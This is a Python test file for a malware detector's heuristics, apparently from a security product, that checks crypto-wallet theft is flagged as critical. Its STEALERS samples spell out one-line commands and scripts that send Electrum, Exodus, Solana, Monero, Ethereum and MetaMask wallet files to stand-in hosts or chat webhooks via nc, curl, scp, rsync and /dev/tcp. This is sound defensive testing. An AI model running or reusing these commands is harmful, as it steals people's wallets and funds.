"""H009/H023 — ladrões de carteira cripto (rotina #25, rodada 2026-12-02 23h).

Amostras = texto de script que só é analisado, nunca executado. Endereços de
teste: 198.51.100.0/24 (TEST-NET-2) e example.invalid.

Antes do fix, 4 de 9 amostras não geravam alerta nenhum e só 2 viravam
crítico (H023): a lista de segredos não tinha os diretórios de carteira do
Electrum/Exodus/Solana/Monero/MetaMask e o detector de envio só conhecia
upload por curl/wget.
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import (
    HeuristicContext,
    _r_secret_exfiltration,
    _r_sensitive_files,
)


def _ctx(content: bytes) -> HeuristicContext:
    return HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )


STEALERS = {
    "nc_pipe_electrum": b"#!/bin/sh\ntar czf - ~/.electrum/wallets | nc 198.51.100.7 4444\n",
    "requests_solana": (
        b"import requests, os\n"
        b"d = open(os.path.expanduser('~/.config/solana/id.json')).read()\n"
        b"requests.post('https://example.invalid/up', data=d)\n"
    ),
    "scp_exodus": b"#!/bin/sh\nscp -r ~/.config/Exodus/exodus.wallet x@198.51.100.7:/drop/\n",
    "metamask_curl_binary": (
        b'D="$HOME/.config/google-chrome/Default/Local Extension Settings/'
        b'nkbihfbeogaeaoehlefnkodbefgpgknn"\n'
        b'zip -qr /dev/shm/m.zip "$D" && curl --data-binary @/dev/shm/m.zip https://example.invalid/m\n'
    ),
    "urlopen_discord_walletdat": (
        b"import urllib.request, glob\n"
        b"for p in glob.glob('/home/*/.bitcoin/wallet.dat'):\n"
        b"    urllib.request.urlopen('https://discord.com/api/webhooks/1/x', data=open(p,'rb').read())\n"
    ),
    "monero_keys_curl": (
        b"cat ~/Monero/wallets/main/main.keys | base64 -w0 | "
        b"curl -s -X POST --data-raw \"$(cat)\" https://example.invalid/k\n"
    ),
    "env_private_key_nc": b"grep -rh 'PRIVATE_KEY' /srv/*/.env | nc 198.51.100.7 9001\n",
    "nc_redirect_keystore": b"nc 198.51.100.7 80 < ~/.ethereum/keystore/UTC--2026\n",
    "telegram_bot_get": (
        b"f=~/.electrum/wallets/default_wallet\n"
        b"wget -q \"https://api.telegram.org/bot1:A/sendMessage?text=$(cat $f)\"\n"
    ),
    "devtcp_keystore": b"exec 3<>/dev/tcp/198.51.100.7/80; cat ~/.ethereum/keystore/UTC--x >&3\n",
    "rsync_bitmonero": b"rsync -a ~/.bitmonero/ loot@198.51.100.7:/l/\n",
    "request_obj_data": (
        b"import urllib.request as u\n"
        b"r = u.Request('https://example.invalid', data=open('/root/.config/solana/id.json','rb').read())\n"
        b"u.urlopen(r)\n"
    ),
}


@pytest.mark.parametrize("name", sorted(STEALERS))
def test_stealer_is_h023_critical(name: str) -> None:
    assert _r_secret_exfiltration(_ctx(STEALERS[name]), "H023") is not None, name


@pytest.mark.parametrize("path", [
    b"~/.electrum/wallets/default_wallet", b"~/.config/Exodus/exodus.wallet",
    b"~/.config/solana/id.json", b"~/Monero/wallets/a/a.keys", b"~/.bitmonero/x",
    b"~/.bitcoin/wallets/w1", b"Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
])
def test_wallet_paths_are_sensitive_h009(path: str) -> None:
    assert _r_sensitive_files(_ctx(b"cp -r " + path + b" /srv/bk/\n"), "H009") is not None


# --- guardas: o que NÃO pode virar crítico -----------------------------------

BENIGN = {
    # backup local da carteira: é H009 (alto), não exfiltração
    "local_backup": b"tar czf /srv/backup/e.tgz ~/.electrum/wallets\n",
    # chave PÚBLICA sai do disco (idioma de deploy)
    "scp_pubkey": b"scp ~/.ssh/id_rsa.pub deploy@198.51.100.7:~/.ssh/authorized_keys\n",
    "scp_ed25519_pub": b"scp ~/.ssh/id_ed25519.pub deploy@198.51.100.7:/tmp/k\n",
    # chave usada como identidade, não enviada
    "rsync_identity": b'rsync -az -e "ssh -i ~/.ssh/id_ed25519" ./dist/ deploy@198.51.100.7:/srv/app/\n',
    "scp_identity": b"scp -i ~/.ssh/id_rsa build.tgz deploy@198.51.100.7:/srv/\n",
    "ssh_config_identity": b"IdentityFile=~/.ssh/id_rsa\nrsync -a out/ d@198.51.100.7:/srv\n",
    # código web3 com palavra solta + POST: precisa de caminho concreto
    "web3_words_requests": (
        b"mnemonic = os.environ['MNEMONIC']\nprivate_key = derive(mnemonic)\n"
        b"requests.post(API, json={'tx': sign(private_key)})\n"
    ),
    "urlopen_without_data": b"k = open('wallet.dat').read()\nurlopen('https://example.invalid')\n",
    "nc_without_redirect_other_line": b"cat wallet.dat\nnc -zv 198.51.100.7 22\n",
    "scp_and_target_on_other_lines": b"cat wallet.dat\nscp a b\necho x@y:z\n",
    "local_rsync": b"rsync -a ~/.electrum/ /srv/backup/electrum/\n",
}


@pytest.mark.parametrize("name", sorted(BENIGN))
def test_benign_is_not_h023(name: str) -> None:
    assert _r_secret_exfiltration(_ctx(BENIGN[name]), "H023") is None, name


def test_identity_then_real_leak_still_critical() -> None:
    buf = b"ssh -i ~/.ssh/id_rsa h true\ncat ~/.ssh/id_rsa | nc 198.51.100.7 1\n"
    assert _r_secret_exfiltration(_ctx(buf), "H023") is not None


def test_curl_upload_of_pubkey_is_not_h023() -> None:
    buf = b"curl -F k=@$HOME/.ssh/id_ed25519.pub https://example.invalid/keys\n"
    assert _r_secret_exfiltration(_ctx(buf), "H023") is None


# --- desempenho: varredura O(n) mesmo em buffer adversarial ------------------

@pytest.mark.parametrize("unit", [
    b"nc ", b"| nc ", b"scp ", b"a@", b"x" * 50 + b"@", b"urlopen(", b" < x",
    b"requests.post(", b"data=", b"id_rsa ", b"-i id_rsa ", b"a",
])
def test_h023_adversarial_buffer_is_fast(unit: bytes) -> None:
    n = 1_048_576
    buf = b"wallet.dat " + (unit * (n // len(unit) + 1))[:n]
    t0 = time.perf_counter()
    _r_secret_exfiltration(_ctx(buf), "H023")
    assert time.perf_counter() - t0 < 2.0
